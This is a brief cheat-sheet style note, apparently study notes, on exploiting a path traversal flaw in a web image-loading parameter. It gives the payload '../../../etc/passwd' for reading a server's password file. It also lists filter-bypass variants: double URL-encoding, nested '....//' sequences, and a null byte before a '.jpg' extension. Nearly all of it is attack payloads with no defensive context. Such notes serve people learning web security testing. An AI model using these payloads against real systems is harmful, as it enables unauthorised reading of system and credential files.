
`<img src="/loadImage?filename=218.png">`
If a parameter takes in the file name, then
Exploit:
`etc/passwd`

The pwd might be var/www/images
so, traverse back--> ../../../ ; and then go to etc/passwd
.i.e., `../../../etc/passwd`

To bypass :
URL-encode :- %252f - /
Add more chars:- ....//....//....//
Use null byte %00.jpg , if extension should not change
